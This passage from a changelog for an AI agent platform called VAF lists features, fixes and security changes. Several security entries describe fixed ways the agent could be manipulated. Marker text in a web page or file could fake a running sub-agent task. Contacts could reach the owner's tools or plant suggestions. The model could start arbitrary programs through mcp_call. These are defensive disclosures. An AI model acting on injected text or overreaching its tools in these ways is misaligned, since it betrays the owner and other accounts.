  before each generation of a turn, and after the turn `last_turn.rounds` lists them as
  `vaf.TurnRound(round, tool_call_ids, answer)`: which tool calls each round made and which
  rounds were answers. `vaf prompt --output-format stream-json` carries the event too.

### Changed

- **Long Python runs no longer end in a bare timeout.** `python_sandbox` now prints as it
  goes, so a run stopped at its time limit (120 s by default, at most 600) returns everything
  it printed so far and says how to continue, and a failed run shows its output next to the
  error. `background=true` starts long work and returns at once; the chat gets the output and
  exit code as a new message when the run ends (at most 8 h by default). Ask the agent to stop
  it, or use `vaf env kill`. At most eight background runs at a time per sandbox. In a
  terminal that does not run the reports (`vaf run --web`), background runs and background
  commands are refused up front instead of promising a message that never comes.
- **The llama.cpp and vLLM cards now say in the same way whom each engine is for, what it
  needs and how long it takes to start**: llama.cpp for everyday tasks on personal PCs, laptops
  and edge devices, vLLM for servers and high-end PCs that answer many requests at once, in
  Settings > AI & Model, the first-run wizard and the terminal's full-screen settings.
- **Standing grants moved to Settings > Account**, below your signed-in devices and tokens: what
  you allowed "always" or for a chat, and your trusted folders, sit with the rest of your own
  account instead of between the connections. The settings search now finds them, and the
  security overview points there. An admin still sees another account's grants in the user
  editor.
- **Settings tabs no longer slide or fade in.** The Local Network tab slid in from the right;
  every tab now simply appears.
- **While a chat, the chat list or a settings section loads, a grey outline of it stands in
  its place** instead of a spinner, an empty area or a false "nothing here", and nothing jumps
  when the content arrives. Opening the app shows the newest chat where it stays: no welcome
  screen first, and the input box no longer floats in the middle and then sinks. A loaded
  conversation appears at once instead of sliding in.
- **On a phone, an API key's state** (stored, change, delete) now sits on its own line under
  the key's name instead of squeezing the name onto two lines.
- **The per-user browser pool now sizes itself by free memory** (`browser_pool_max: "auto"`,
  the new default): a personal browser starts for each person who needs one as long as the
  machine can hold its full 2 GB cap above the free-memory floor, never fewer than the former
  fixed two would have served, at most 16. A fixed number still works as before, and a stored `2` becomes `"auto"`
  once. Update and Repair and `vaf repair --check` show how many run and how many more fit,
  and a strict refusal now says whether the count or the memory was the limit.
- **API models and prices refreshed (as of 2026-10-29).** One catalog now feeds the model
  lists in Settings and the usage cost estimate, so every model you can pick has a price.
  The OpenAI default moves from `gpt-4o` (shut down by OpenAI on 14 January 2027) to
  `gpt-5.6-terra`, the DeepSeek default to `deepseek-flash`; saved models that a provider
  has retired are switched to their successor on start, and `gpt-4o` keeps working until
  its shutdown day. The estimate now uses each model's own cache discount and the higher
  price for very long prompts, and prices OpenRouter's Claude models instead of treating
  them as unknown. `vaf usage show` prints the date the prices were checked.
- **When a refusal names the tool to use instead, the agent now gets that tool for the rest of
  the turn**, but only a tool your account may use. A workflow step that needs the network is
  now answered in one short message that points to the Python sandbox, which has network but
  keeps everything in the sandbox, or to the host shell when the result must land on your
  computer, where you confirm each command. Before, the message named the host shell even
  where you could not use it, and a long plan's message was cut in the middle.
  For embedders: `vaf.advise_tools` lets a tool name the tool a model should call next;
  `ToolCallOutcome` carries the accepted names in `advised_tools`.

### Fixed

- **A container Docker reports healthy is no longer "still starting".** `vaf health`,
  `vaf repair --check` and the Update and Repair dialog no longer report a container as still
  starting once Docker reports it healthy and it answers. Right after a start the verdict
  becomes ok as soon as the stack is up, instead of staying degraded until the longest start
  period (two minutes for the speech services) has run out.
- **Existing installs now receive the WhatsApp bridge's dependency fixes.** The bridge
  compared only the Baileys version with its lockfile, so a patched package further down
  (follow-redirects, music-metadata) never reached an installed bridge, not through `vaf update`
  and not at a bridge start. It now compares every package. `vaf update` or the next bridge
  start installs what the lockfile pins, in a separate folder that replaces the old packages
  only once it is complete, so a failed install leaves the bridge working with what it had.
- **Chat: each round of thinking gets its own place in the step timeline.** When the model
  thinks again, after a tool, after a safeguard sent it back or after a correction, each round
  now gets its own thinking block and its own text in the step timeline, in the order it
  happened, live and after a reload. Text written before a tool call no longer appears below
  the tool card. The same holds in the terminal app.
- **A small model that gets stuck in a long chat is caught.** When the model keeps saying it
  will do something and then does nothing, repeats the same reply, answers in another language
  or ignores your "yes", VAF notices, in any language. It then asks the model once more, this
  time telling it which tool to use, and tells you honestly when it stays stuck. A tool that
  ran and failed does not count, and a question you ask is simply answered. VAF only ever makes
  the model use tools it could already use without asking you: the sandbox (whose network
  reaches the internet and your local network), your own files (and the shared folder of rooms
  you joined), and web search and fetch. It never makes it use a tool that needs your OK, sends
  a message, is a delete tool or acts in a room's conversation; in a project environment the
  sandbox works on your real project folder, so what it removes there is gone. The reply you
  already read stays on screen, and `vaf health` shows how often it happened in the last
  hour. Admins can switch it off with `model_health_guard_enabled`. The old opt-in false-promise retry is
  removed; if you had switched it on, that setting is now ignored.
- **A long chat with a local model no longer loses its context on every message.** The token
  count before a reply counted the description of every tool, although only the tools chosen for
  the message are sent, so each message triggered an emergency cleanup. If the cleanup does run,
  it keeps your request, and the summary of the conversation no longer falls back to an older
  one in the middle of a reply.
- **A reply that claims a result the tools did not deliver gets one correction, then a note.**
  VAF asks the model once to correct it and then adds a short line, in your language, that the
  claim is unconfirmed, instead of a third rewrite.
- **Temporary workflows with shell steps run, or say at once what to fix.** A shell step now runs
  in the shell instead of failing inside the Python sandbox, in the workflow's own project
  folder. A plan that cannot run (a missing parameter, an unknown tool, a download in the
  offline shell, a host command that would need your OK) is answered right away with what to
  fix, before anything starts.
- **vLLM now starts on NVIDIA GPUs without the CUDA developer tools** (such as an RTX 3080),
  where it used to crash a minute into its start. Switching to vLLM now starts it once as a
  test and only switches when it answers.
- **A vLLM start that failed is not retried over and over.** The chat and Settings say why it
  failed and how to try again or go back to llama.cpp.
- **When the model does not fit in GPU memory, VAF says how much other programs use** and to
  close them, instead of suggesting a smaller context. Where a slightly smaller context fits,
  it takes that by itself.
- **The setup banner says why a vLLM switch stopped**, and reloading the page no longer
  brings back a finished banner.
- **VAF now sees how much memory an AMD GPU has** (Linux with ROCm). It read 0 before, so the
  automatic model choice treated the card as having none; it may now pick a larger model.
- On Windows with an NVIDIA GPU, a local model started from the tray ran on the CPU. It now
  uses the GPU.
- Settings showed a few words only in English whatever the language: the main provider's
  "Model" field, "(Default)" after a provider's default model and "(Current)" after a stored
  value that is not in the list. On a phone the failover level picker keeps its four steps
  on one scale instead of two loose pairs.
- Choosing a sub-agent provider in the web settings had no effect: sub-agents kept running on
  the main provider. A provider chosen there now takes effect when saved. A choice an older
  version stored that way stays off until it is chosen again: the select now shows it as "Same
  as main model", and `vaf providers` says so. The terminal settings menu no longer shows such
  a choice as active, and the Tool / Workflow model list follows the provider sub-agents
  really use.
- Learning the knowledge in a chat's attachments no longer stores it twice when the
  transfer fails partway with an internal error. The failure is now reported, and the
  memories stored before it stay stored once.
- A model left over from another provider is no longer sent. After switching the main
  provider, the tool and workflow model could still name the old provider's model, and every
  workflow, background step and thinking run failed with an error from the new provider.
  VAF now ignores such a value (also for the browser, vision, voice and failover models),
  uses the provider's own model and prints one warning; Settings > AI & Model > Sub-Agents
  marks the ignored value. Changing the sub-agent, Thinker or failover backup provider now
  resets its model (before, the old model was kept on save), and "Same as main chat" now
  really clears a saved tool and workflow model. If `openai` points at a gateway that serves other
  vendors' models (LiteLLM and similar), only the name set as its model is accepted as an
  explicit model; another `claude-` or `gemini-` name there is now replaced with a warning.
- Two people opening a personal browser at the same moment can no longer both pass a pool
  check that only one of them fits through, and when Docker does not list the running
  personal browsers the pool starts no new one instead of counting them as none.
- A personal browser that was stopped after being unused opens again. Docker gives it new
  ports every time it starts, and VAF kept dialling the old ones, so the browser answered
  "unavailable" after about 30 seconds until VAF was restarted. The agent's browser runs and
  page checks on that browser reach the new ports too.
- With `VAF_BROWSER_SCRUB=full`, the files mirrored into the browser for uploads come
  back after a same-account clean start. The profile wipe deleted them, and the mirror
  kept treating them as already copied.

### Security

- **A chat cleaned of a credential refreshes only for the people who have it open.** After the
  agent replaced a credential you typed into a chat, the refreshed transcript is now sent only
  to the views of that chat. Before, while VAF was answering in an agent room at the same
  moment, it could also reach the room's owner when several replies ran in parallel.
- **A workflow's project folder is always its own.** Neither its variables nor a step's output
  can point the folder its steps write to, and its shell steps work in, at another place (for
  example VAF's settings folder or another account's projects), and the cleanup of temporary
  files after a workflow only ever removes files in your own projects folder.
- **A saved workflow is data, not code.** Your saved workflows (`~/.vaf/workflows`) are now
  read as data: VAF takes the workflow out of the file without running the file, so a workflow
  whose name or text was crafted to run code on load cannot. A workflow with a step marked
  optional now loads instead of being quietly skipped. A workflow file you write by hand in that
  folder must hold a plain `WORKFLOW = {...}` literal; one that computes its content is skipped,
  and the log names the file.
- **The cleanup after a temporary workflow never deletes through a link.** A link in the
  workflow's folder no longer leads the cleanup to delete the file the link points at, and the
  cleanup only removes files the workflow created.
- **The background agent no longer changes how everybody else's chats run.** While the
  background agent (Thinking mode) worked for one person, everything else VAF did at the
  same time was treated as part of that run: with DeepSeek Auto every chat of every account
  was answered by the pro model instead of flash, other chats stopped showing their status
  and retry notes and their context display, a chat could not change its own goal, and with
  a separate Thinker provider or model in Settings, agents and sub-agents started meanwhile
  used it too. Two background runs at once also took the pro model away from each other.
  The run now keeps all of this to itself; its own calls, and the sub-agents it starts,
  still use the pro model and the Thinker settings. Model calls VAF makes on helper threads
  (tool choice, checks, timeouts, the document and research agents when they run inside the
  chat, attachment learning) are now recorded under the right person and lane in the usage
  records instead of the admin's main chat, and so is a document learned for the Front
  Office. Settings > Thinker model takes effect
  only for a local Thinker; for an API Thinker the provider's own model is used, as before.
- **Files and logins in the shared browser no longer cross from one account to the
  next.** When the shared browser changed hands while a file transfer or the previous
  person's sign-off was still running, that person's workspace files could appear in the
  next person's file picker, a download could reach the wrong account, and the previous
  person's saved logins could take in the next person's. The next person now gets the
  browser only once the previous person's transfers and sign-off have finished; while
  they run, the browser window says so and asks to try again in a moment. Personal
  browsers were not affected.
- **The web build uses postcss-selector-parser 6.1.5.** Version 6.1.4, which Tailwind CSS
  pulls in, parsed a long flat selector such as `.a.a.a...` in quadratic time, so one crafted
  selector could hold a CPU core for seconds. VAF parses only its own stylesheets with it, at
  build time, so no request reached it; the update closes the Dependabot alert.
- **The WhatsApp bridge's lockfile pins follow-redirects 1.16.2.** Version 1.16.1 checked its
  `sensitiveHeaders` option with `instanceof Array`, so a list made in another JavaScript
  realm was ignored and a custom credential header could follow a redirect to another host.
  The bridge never sets that option, so it was not exposed. `vaf update` and the next bridge
  start install it on existing installs.

## [0.1.0a34] - 2026-10-29

### Added

- **`Agent.set_allowed_tools(names)`** fixes which tools an agent offers and runs, for every
  identity, until lifted with `None`, so an agent that answers a stranger cannot use your
  own tools, and a turn under the set never answers a question the agent has open for your
  user, and its prompt carries none of your user's profile, machine paths or other chats;
  `ToolCaller(allowed_tools=)` is the same for a lane of your own. See "Which
  tools this agent may use" in `docs/EMBEDDING.md`.

- **`ToolCaller.call(name, args)`** returns what `execute()` returns plus `dispatched`, which
  is False when the call was refused before the tool started (the allowed set, policy, the
  account allowlist, your authorizer, a gate, a revoked account, arguments that are not JSON).
  Read it instead of the result's prefix when it matters whether the tool could have done
  anything. The type is `vaf.ToolCallOutcome`. See "Running a tool yourself" in
  `docs/EMBEDDING.md`.

- **`vaf.is_error_reply(text)`** tells a turn that failed from a turn that answered. `run()`
  does not raise for a provider that fails during the turn: the failure comes back as the
  answer's text, with the provider's raw answer in it. Ask this before that text reaches
  anybody who must not read it. The failure is not part of the conversation: the next
  `run()` does not show it to the model and `save_session()` does not store it, and the
  same holds for a loop-protection stop. See "A complete example, with error handling" in
  `docs/EMBEDDING.md`.

- **`agent.last_turn` says how the last turn ended.** This only matters for code that
  builds on VAF as a library. `agent.last_turn.failed` is True when the provider failed or
  loop protection stopped the turn before it had an answer. A reply that VAF's checks sent
  back for correction is not an answer yet, so a turn that fails during that correction
  has failed too.
  `agent.last_turn.failure` is the error text that `on_token` received, if there was one.
  It is also set when the agent answered first and a later step failed; `run()` then
  returns only the answer, never the error after it. If you keep your own record of what
  `on_token` received, store it with `vaf.stored_turn_copy` and read it back with
  `vaf.model_text`, which leaves the error out of what a model reads. See "A complete
  example, with error handling" in `docs/EMBEDDING.md`.

- **A restore shows in the security log.** `vaf backup restore` replaces every account, key
  and chat of the machine; it is now the security event "Backup restored", with the backup,
  the proof the person gave in the terminal and whose backup it was. A restore that did not
  complete (it stopped half way, or sandbox environments could not be recreated) is its own
  event, so it is never shown as restored; `vaf backup restore` says so too, names what is
  missing and exits with 1.
- **Backups on a schedule.** `vaf backup schedule daily` (or `weekly`) backs up by itself
  while VAF runs, at a time of day in your timezone, and catches up after a night the
  machine was off. Afterwards the backup folder keeps the newest backup of each of the last
  7 days, 4 weeks and 6 months (`backup_keep_*`; `vaf backup prune` applies it by hand). A
  failed run reaches the admin in the web UI and on the main messenger, once per failure,
  and the health check names it. `vaf server provision` schedules a server daily unless
  somebody already chose. In the web UI it is all under Settings > Advanced > Backups,
  with a Back up now button and the newest backups.
- **A health check a monitor can poll.** `GET /api/health` answers `ok`, `degraded` or
  `down` without an account (HTTP 503 when down), and `vaf health` prints what is behind it
  and exits 0, 1 or 2. Besides the services it checks the disk (the data, the backups and
  Docker's volumes; degraded below 5 GB free, down below 1 GB) and whether the server's
  agent loop still runs, two failures that left every container healthy while no chat got
  an answer. The checks themselves are admin-only (`/api/system/health`).
- **Install without local models, for small servers.** The installer now asks for a profile:
  Full (local), as before, or Lean (API), which downloads no chat, voice-call, speech-to-text
  or text-to-speech model and does not start the speech containers. Chat and speech-to-text go
  to the API providers set in Settings; text-to-speech to a provider, a TTS server you run
  elsewhere (`chatterbox`) or the macOS voice. The two small CPU models, the memory's
  embedding model and the speaker recognition, stay in both profiles. That halves
  the container memory limits (about 4 GB instead of 8) and leaves out a 7.5 GB speech image.
  `./install.sh --server --profile api` sets up a rented server this way, `vaf profile api`
  or the switch at the top of Settings > AI & Model changes an existing installation (it
  stops the local model server and the speech containers; `--prune` also removes the speech
  images), and both show what is left out and which setting still points at a local model.
  The browser stays in both profiles. The README's installation steps now name the command
  for a rented server without a GPU, and its command list names `vaf profile`.
- **Backups.** `vaf backup create` writes everything VAF keeps into one encrypted file: the
  chats, memories and accounts (a dump of the database), the keys, the mail, message,
  calendar and contact databases, the people's working folders, the sandbox environment
  volumes and the browser profiles. It is an `age`-encrypted tar that this machine and your
  recovery key can open, verified right after it is written; `vaf backup verify` checks one
  later and `vaf backup list` shows them. Without the database no backup is written.
  `vaf backup restore` puts one back, on the same machine or a new one (with the recovery
  key): it checks every file first, backs up the current state, keeps the new machine's own
  key and re-opens every encrypted store under it, restores the database with its roles and
  brings the sandbox environments back. A restore whose sandbox environments could not come
  back on this machine is refused before anything changes.

- **Change your own password in Settings, Account.** There was no page for it: only an admin
  could reset passwords. It asks for the current password and, when 2FA is set up, the code
  from your authenticator app.
- **A way back in when the admin password is forgotten.** `vaf users reset-password NAME` sets a
  new password in a terminal on this computer, and the second factor is set up again at the
  next login. It takes the admin password or, when that is gone, the recovery key from
  `VAF-BackThisUp.md` (`--recovery-key`), and it only runs for a person at the terminal, never
  from a script or the agent. `vaf users list` shows the accounts. Every password reset, in the
  terminal or by an admin in Settings, now appears in the security log.

- **Your own certificate, checked and served at once.** Settings, Local Network, Certificate (or
  `vaf server cert set --cert FILE --key FILE`) checks a certificate before using it (key, chain,
  expiry, which of your addresses it names) and serves it without a restart; `vaf server cert
  reset` or "Back to VAF's own certificate" goes back to VAF's own. `vaf server ca` and the
  settings show the fingerprint of VAF's certificate authority, so you can compare it with what
  a device shows before you trust it. Room invitations to other machines now name the authority
  of the certificate you serve, and a joining machine also checks that the certificate names
  the host it dials. The invitation names a host only when it is this machine (its own
  name, or a name that resolves to it here) and otherwise says why there is no lane for
  other machines. Installing this update takes one restart of VAF (and the web rebuild
  `vaf update` does) for the section to appear; after that a certificate change needs none,
  except under `vaf run --web`, which loads a change made in a terminal at its next start.
  Your existing authority is kept, so devices that trust it keep working.

### Security

- **Sign-ins, sessions and the HTTPS port are hardened (the entries below).** They take effect
  after a restart of VAF; `vaf update` has the web UI rebuilt at that start. VAF is meant for
  your LAN and your VPN only: the app refuses public addresses, and putting it on the public
  internet is not supported.

- **The agent no longer starts a program of its own choosing through `mcp_call`.** The raw
  MCP tool took the command that starts a local MCP server from the model and ran it on this
  computer, for every account and with no question asked, so a chat or a coding run could
  start any program. It now reaches only a server an admin registered under Settings,
  Advanced, MCP, named by `server`; any other command is refused for every account, the
  admin's included. A call on a registered server obeys the rules of that server's own
  `mcp_<server>_<tool>` tool: an account whose tool list leaves that tool out is refused,
  switching MCP tools off in Settings switches them off here too, and a tool that asks for a
  confirmation, or a server where every account signs in, stays with its own tool. A coding
  run reaches only tools set to `read`. A remote server at a `server_url` without a login is
  reached as before, outside a coding run. Takes effect after a restart of VAF.

- **Each chat's working memory is now kept under its exact id.** A signed-in account could
  open another account's chat working memory (goal, plan, tasks, notes) by starting a chat
  whose id differed from it only by a dot or a space, and write into it. The browser may now
  only start chats with ids the server hands out, an id with a path separator or `..` is
  refused everywhere, and the working memory of a WhatsApp chat whose account name holds a
  space or a letter outside A-Z starts empty once. An account could also read the WhatsApp
  chat history of another account whose name begins with its own ("anna" and "anna_m"); the
  history now goes only to the account that owns the chat. Takes effect after a restart of
  VAF.

- **Turning on Local Network in Settings asks other devices to sign in at once.** Before, a
  VAF started with Local Network off and switched on later let other devices in without a
  sign-in, as the machine's admin, until it was restarted. With Local Network off, the web UI
  now answers this machine only, its HTTPS port included.

- **A device outside your local network and your VPN gets a short "not reachable from here"
  page instead of the login page.** The page says to connect through the VPN, or to run
  `vaf server status` on the machine VAF runs on. VAF refuses such a device before it shows
  anything, its live connections included (agent rooms, the interactive browser), and a room
  invitation names a LAN address only while that network is admitted.
  `vaf server provision` turns "VPN only" on when it first sets up a rented server with a
  public address, and says when ufw is switched off, when it cannot confirm ufw is on, or
  when nothing is admitted yet, instead of reporting the port as opened. `vaf doctor`,
  `vaf server status` and Settings, Local Network, Remote access warn while the machine has a
  public address. The documentation says it plainly: an agent's login page on the public
  internet is close to negligent; reach VAF over a VPN. Details: "Scope: private networks
  only" in `docs/setup/NETWORK_FEATURES.md`.

- **On other devices, mail and WhatsApp drafts and memory answers appear as they are
  written, and a device whose session ended goes back to the sign-in page.** Before, those
  answers arrived all at once at the end, and a device whose session had ended kept trying
  to reconnect. Pages now also reach other devices compressed. Restart VAF after updating.

- **The HTTPS port holds against a device on the same network.** A connection that does not
  finish its request headers within 15 seconds is closed. One that sends more than 16 KiB of
  request headers, a body larger than 128 MiB, or an upload that stalls for a minute gets a
  short sentence saying why. A device that sends more than 16 requests without waiting for
  the answers is disconnected; browsers never do. Once 512 connections are open, the port
  turns new requests and live connections away until some close. VAF raises its own
  open-file limit at start (a systemd service starts with 1024), so slow connections fill
  those 512 places instead of starving the whole service; only a flood of several hundred
  new connections a second still needs a firewall in front. Very old devices, from before
  about 2014, can no longer connect: every HTTPS listener of VAF now accepts only modern
  encryption. With the `FORWARDED_ALLOW_IPS` environment variable set to `*`, a device on
  the network counted as this machine on the port and under `vaf run --web`; that variable
  no longer decides it. Restart VAF after updating. Details: "The HTTPS door holds" in
  `docs/setup/NETWORK_FEATURES.md`.

- **When the HTTPS port ends a connection, the device still gets what it is owed, and no
  device can keep the connection open.** A refused upload gets its short sentence: VAF reads
  and discards the rest of the upload for up to 30 seconds before it closes, so the sentence
  is not lost; an upload that is still going after that, or pauses for 5 seconds and then
  sends again, may see a reset instead. A device still reading the last answer gets all of
  it while it keeps reading, unless it reads only a few kilobytes a second; one that takes
  nothing for a minute, or never answers the end of the connection within 10 seconds, is
  disconnected, and so is a device that ends its own side and then reads nothing. A device
  refused for its network is disconnected after its first refusal. Restart VAF after
  updating.

- **A live connection to a device that reads nothing no longer piles up in memory.** VAF now
  needs uvicorn 0.53 or newer (and websockets 14 or newer) and serves every WebSocket with
  uvicorn's handling that makes VAF wait for a slow device. uvicorn 0.50 to 0.52.0 used a
  default without that wait, so whatever VAF sent to such a device was kept in memory without
  a limit. `vaf update` and the installers bring the newer uvicorn; a source checkout updated
  by hand needs `pip install -r requirements.txt`. Restart VAF after updating.

- **A relay in front of the web UI's port no longer makes its visitors the machine owner.** A
  reverse proxy on the same machine pointed at port 3000 (an nginx for the LAN, Tailscale
  Serve inside your tailnet) connects to VAF from the machine itself, and the web UI's API
  door did not pass on who the visitor was, so VAF took every visitor for you, with no
  sign-in at all. The door passes the visitor on now, VAF reads the client a relay names the
  same way on every port, from every `X-Forwarded-For` line a request carries (a relay that
  adds a line of its own puts the visitor in the last one), and the desktop window stays your
  own as before. Such a relay must write `X-Forwarded-For`; a raw port forward such as
  `ssh -R` names nobody, so never put one in front of VAF.

- **Sign-ins hold against guessing.** A wrong two-factor code now counts like a wrong
  password, and your own correct login no longer resets the count for the address you sign
  in from. An account is held after repeated failed logins from any number of addresses
  (new setting `local_network_rate_limit_account_attempts`, default 10 per window); the
  machine itself and addresses that signed in to the account before are not held, so nobody
  who knows your name can lock you out of your own devices. A two-factor code works only
  once, and five wrong codes hold the account's code wherever it is asked (sign-in,
  password change, an admin's confirmation), each time longer within a day; a code typed
  again right after it worked is refused with "wait for the next code" and not counted. A
  held login says how long to wait, in your language, and is recorded in the security log
  ("Too many login attempts"). The step between password and code now lasts 15 minutes
  instead of a day; after that the page says the sign-in took too long, and you sign in
  again. For your own programs: a wrong code at `POST /api/auth/verify-2fa` now answers 401
  (it was 400), a code that was already used 400 with `"code": "code_spent"`, a step that
  ran out or began before a password change 401 with `"code": "sign_in_expired"`, and a
  held request 429 with `Retry-After`. Known and unknown account names now take the same
  time to answer, and password checks no longer stall other chats while many logins arrive.

- **Signing out really ends a session.** Signing out used to delete the browser's cookie and
  nothing else, and a password change, an admin's reset or a deactivation ended no session at
  all, so a token copied from a shared or stolen device kept working for its whole day. Now
  signing out ends that session, changing your password signs out your other devices at once
  (the one you changed it on stays signed in), and an admin's password or 2FA reset, a
  deactivation and `vaf users reset-password` sign out every device of that account. Open
  chats of those devices disconnect (if `vaf users reset-password` cannot reach the running
  VAF, it says so: restart VAF then). A window whose session ended shows the sign-in page
  and says why. Signing in twice in the same second no longer fails.

- **The browser keeps no token a script can read.** The web UI used to copy its access token
  into the page's local storage and into the chat connection's address, where any script
  running in the page could read it and use it from anywhere until it expired. It now uses
  only the HttpOnly cookie, and the copy an older version left behind is removed at the next
  page load. For your own programs: sign-in, the 2FA step and the first-run setup no longer
  return an access token (`POST /api/auth/verify-2fa` answers `{"ok": true}`,
  `POST /api/auth/login` without a second factor `{"user": ...}`, `POST /api/auth/bootstrap`
  `{"temp_token", "user"}`). Create a token for your script under Settings, Account, Tokens
  for programs (or `vaf users token NAME --label TEXT` on the machine) and send it as
  `Authorization: Bearer <token>`. A token acts as its account, lives 7 to 365 days and can
  be revoked there. The machine itself still needs no token. Restart VAF after updating;
  `vaf update` rebuilds the web UI at that start.

- **See and end your sessions.** Settings, Account lists every device signed in to your
  account, with its address and last use, and your tokens for programs. Sign out one device
  or all others; an admin can sign an account out everywhere, and `vaf users sessions` and
  `vaf users sign-out` do the same in a terminal. Restart VAF after updating; `vaf update`
  rebuilds the web UI at that start.

- **A sign-in on another device ends after a week without use, and lasts a month at most.**
  It used to last a day whether used or not. It now ends after 7 days without use
  (`local_network_session_idle_days`) and after 30 days at the latest
  (`local_network_jwt_expiry_hours`, now 720; a stored 24, the old default, becomes 720 at the
  first start). The desktop window on the machine itself now really stays signed in for 30
  days, with no inactivity limit. An admin who wants a daily sign-in sets
  `local_network_jwt_expiry_hours` to 24. That window's session opens nothing from another
  device, so a copied cookie of it does not carry the 30 days elsewhere. Signing in again in
  the same browser now ends the session it replaces, which used to stay valid for its whole
  life. Restart VAF after updating.

- **You hear about new sign-ins and guessing.** A sign-in from an address your account has
  not used in 30 days, repeated wrong passwords, and wrong 2FA codes after a correct
  password each send a message to your main messenger and the notifications, in your
  language. The last two also go to the admin. A sign-in from a new address is also the
  security event "Sign-in from a new address". Restart VAF after updating.

- **A script policy, reporting first.** Pages now carry a content security policy for scripts
  in report-only mode: nothing is blocked yet, and what it would block is written to the
  webui log (Logs window, lines starting with `[CSP]`), so the policy can be enforced once
  those reports are clean. Pages are now rendered per request, which the policy needs.
  Restart VAF after updating; `vaf update` rebuilds the web UI at that start.

- **2FA is required for every account, with no switch.** The `local_network_require_2fa`
  setting no longer changed anything (every account already had to set up its second factor
  at its first sign-in) and is gone, together with its `vaf doctor` warning. A value left in
  an older `config.json` is ignored. Restart VAF after updating.

- **Passwords need 12 characters and may not be a common one.** Every new password, from
  the setup wizard, `vaf setup`, an admin's new account, your own change in Settings or
  `vaf users reset-password`, is checked against the 10,000 most common passwords of that
  length. Existing passwords keep working; change a shorter one in Settings, Account. For
  your own programs: a refusal carries `"code": "password_too_short"` or
  `"password_common"`, and `POST /api/auth/bootstrap` now answers every refusal with
  `{"detail", "code"}`. Restart VAF after updating; `vaf update` rebuilds the web UI at that
  start.

- **The API documentation needs a sign-in.** `/docs` and `/openapi.json` were open to every
  device on the network when VAF ran with `vaf run --web`. The machine itself still opens
  them without one. Restart VAF after updating.

- **The first visitor can no longer make themselves the admin.** While no admin existed,
  any device VAF admits could open the setup page and create the admin account, on a rented
  server the provider's own network included. A browser on another device now needs a setup
  code: run `vaf setup code` in a terminal on the machine VAF runs on (over SSH on a server)
  and enter the code it shows. The window on the machine itself and `vaf setup` need no
  code.

- **An account name can no longer forge lines in the security log.** A login attempt with a
  line break in the name wrote a second, made-up line into the readable security log (the
  Logs window); every event is one line there now, and a name or a request header that looks
  like more fields or another event is shown in quotes.

- **The unused refresh token is gone.** Every sign-in also handed out a refresh token that
  stayed valid for 7 days, was stored nowhere, and survived signing out and a password
  change; nothing in VAF used it. `POST /api/auth/refresh` no longer exists and the sign-in
  answers carry no `refresh_token`. A client of your own that used it signs in again instead.

- **Pages through the HTTPS port can no longer be framed by another site.** The login and
  the app served to other devices carried no anti-framing headers; they do now. HSTS is no
  longer sent for `localhost`, nor for any name whose first part (before the first dot) is
  this machine's host name or the first part of its FQDN, such as `myhost.local` or a
  router's `myhost.lan`, and it no longer extends to subdomains, so it cannot force the
  other plain-HTTP apps on this machine to HTTPS for a year; a browser that holds such a pin
  from an earlier version drops it at the next visit. A name set up for VAF with a
  certificate of its own still gets it.

- **Messages meant for you on Telegram no longer go to a contact.** When a contact you
  allowed, a relay contact or somebody the open Inbound answered wrote to your agent on
  Telegram, VAF took their chat as the place to reach you: your reminders, automation
  results, background questions and the agent's notes to you went to that person and were
  kept in their chat. Only your own paired Telegram now decides where VAF reaches you, and a
  chat that pointed somewhere else is put back to your paired Telegram before VAF next
  writes to you, with an entry in the security log ("Delivery chat corrected"). Writing to
  your agent from a Telegram group chat no longer moves where it reaches you either. If your
  Telegram is not paired under Settings, Connections, Telegram, pair it there so VAF can
  reach you. Restart VAF after updating so the fix takes effect.

- **Inbound answers contacts with their tools only.** When the agent answered a contact, it
  could still reach your memory, your contact book and your identity settings, any other
  tool the model named still ran, and a contact could make it send you a suggestion as if
  it came from the agent's own background thinking, which your next "yes" would have
  carried out. A contact's turn now gets exactly the Inbound tools (the send tools for the
  note to you, web search, the contact's own history) and everything else is refused. The
  note to you about a contact now reaches you on the first try. Restart VAF after updating
  so the fix takes effect.

- **A contact can no longer answer the agent's questions to you.** When the agent had asked
  you something in the background and a contact wrote in on WhatsApp, Telegram, Discord or
  mail before you answered, the contact's message counted as your answer: the contact's turn
  saw your question, the action it proposed and what it had found, the question was marked
  answered, and the agent stopped waiting for you. A contact's turn now leaves your open
  questions alone and no longer sees what you last wrote in another chat. Restart VAF after
  updating so the fix takes effect.

- **A contact no longer receives VAF's internal error text.** When the agent's answer to a
  contact on WhatsApp, Telegram or Discord failed, the contact got the internal error, most
  often the AI provider's raw failure, which can name file paths, ids and a masked key; after
  a voice note it was read aloud. A stop at the daily API budget told them your spend. A
  contact now gets a short fixed sentence asking them to try again later, as text, in the
  language on their contact record (English when it names none). An answer by mail is not
  sent at all and the mail waits for you. A failed answer also no longer stays in what the
  agent reads on the next message, so it cannot repeat it when asked what happened; that is
  true in your own chats too, the summary of a finished sub-agent included. In an agent room,
  a turn that failed no longer posts its error into the room. The web UI still shows the
  error, and your own messenger chats still receive it in full. Restart VAF after updating
  so the fix takes effect.

- **A refused tool call no longer teaches every account a lesson.** When a call was turned
  away before the tool ran (a tool not enabled for the account, an administrators-only tool,
  your application's veto, an account whose access was just taken away, a confirmation nobody
  could give), the agent took the refusal for the tool's own error: it fed the tool's learned
  know-how back with "retry if appropriate" and could save the refusal, with the call's
  arguments, as a learned pitfall that every account on the machine then read. A refused call
  now teaches nothing; a tool that ran and failed still does. Restart VAF after updating so
  the fix takes effect.

- **A sub-agent marker in a tool name or in a tool's text no longer fakes a running task.** A
  tool name the model chose, a web page, a file or a message containing the text of VAF's
  sub-agent marker ended the turn with "the coding_agent is now working on your request" for a
  task that did not exist, hid the real tool result, and inside a workflow paused the run to
  wait for it. The marker of a real task another chat or agent room had started could also
  hand that task's result to the wrong conversation, and a workflow step that waits for its
  sub-agent could take that task's result or, when stopped, cancel that task. The marker now counts only for a
  sub-agent this call actually started. Restart VAF after updating so the fix takes effect.

- **Archived chats, agent rooms and word suggestions are encrypted on disk like the chats.**
  Their writers already encrypted every new file, but the start-up sweep that encrypts what
  is left from before did not know them, and once it found the other stores clean it turned
  plaintext reads off: a plaintext archived chat then vanished from the archive view. The
  sweep and the check that guards the key now read one list of stores. The thinking
  workspaces and the logs under the data directory are now owner-only as well; the sweep
  had been closing a folder that no code writes.
- **The recovery key now brings back every password store.** It used to open the key store
  alone, so after a reinstall the chats and memories came back while the stored API keys, mail
  passwords and credentials for commands were lost. A new recovery key also carries the machine
  key that seals those stores, and `vaf secure recover` opens them again on the new machine
  and puts that machine's key into the recovery key's file, so the same key works the next
